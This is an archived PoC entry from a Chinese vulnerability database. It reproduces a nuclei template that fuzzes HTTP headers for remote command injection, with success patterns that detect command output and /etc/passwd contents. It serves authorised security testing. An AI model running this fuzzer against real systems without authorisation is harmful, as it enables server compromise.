---
title: 'header-command-injection: Header - Remote Command Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 无
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/header-command-injection.yaml
biupoc_url: https://poc.biu.life/ti/9gyZdlv1FBMT7BFZXCbAVfD4xSQ1anaFaaGtYHkpB9InQqJZCi-X-zckIyyuktSIfq02clzpFQeauKFloAWuQPPB_63lpA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/header-command-injection.yaml
- https://owasp.org/www-community/attacks/Command_Injection
- https://portswigger.net/web-security/os-command-injection
- https://portswigger.net/web-security/host-header
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection
- https://iaraoz.medium.com/host-header-injection-a-practical-methodology-for-security-testing-c5dab8abf2cf
- https://github.com/daffainfo/AllAboutBugBounty/blob/master/Host%20Header%20Injection.md
- https://cybertamarin.medium.com/remote-code-execution-in-php-8-1-0-dev-via-http-header-injection-cyber-tamarin-f151f741f724
- https://www.imperva.com/learn/application-security/command-injection/
---

# header-command-injection: Header - Remote Command Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9gyZdlv1FBMT7BFZXCbAVfD4xSQ1anaFaaGtYHkpB9InQqJZCi-X-zckIyyuktSIfq02clzpFQeauKFloAWuQPPB_63lpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：无
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Headers were tested for remote command injection vulnerabilities.

## PoC

```yaml
id: header-command-injection

info:
  name: Header - Remote Command Injection
  author: geeknik
  severity: critical
  description: Headers were tested for remote command injection vulnerabilities.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 7650
  tags: fuzz,rce,fuzzing,vuln

http:
  - raw:
      - |
        GET /?{{header}} HTTP/1.1
        Host: {{Hostname}}
        {{header}}: {{payload}}

    payloads:
      header: helpers/payloads/request-headers.txt
      payload: helpers/payloads/command-injection.txt
    attack: clusterbomb
    host-redirects: true
    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: word
        words:
          - "uid="
          - "gid="
          - "groups="
        condition: and

      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 4a0a00473045022100eafec99827893ac236d9ecc25126b35fc2b206e65bbbb162a03539955f9e0f4602200e5fd3d7144526be4c439c6f3bb825fc47b2813210ad6c250f1defab93580c13:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_header-command-injection-header-remote-command-injection.yaml`](../../pocs/2025/2025_header-command-injection-header-remote-command-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/header-command-injection.yaml
- https://owasp.org/www-community/attacks/Command_Injection
- https://portswigger.net/web-security/os-command-injection
- https://portswigger.net/web-security/host-header
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection
- https://iaraoz.medium.com/host-header-injection-a-practical-methodology-for-security-testing-c5dab8abf2cf
- https://github.com/daffainfo/AllAboutBugBounty/blob/master/Host%20Header%20Injection.md
- https://cybertamarin.medium.com/remote-code-execution-in-php-8-1-0-dev-via-http-header-injection-cyber-tamarin-f151f741f724
- https://www.imperva.com/learn/application-security/command-injection/
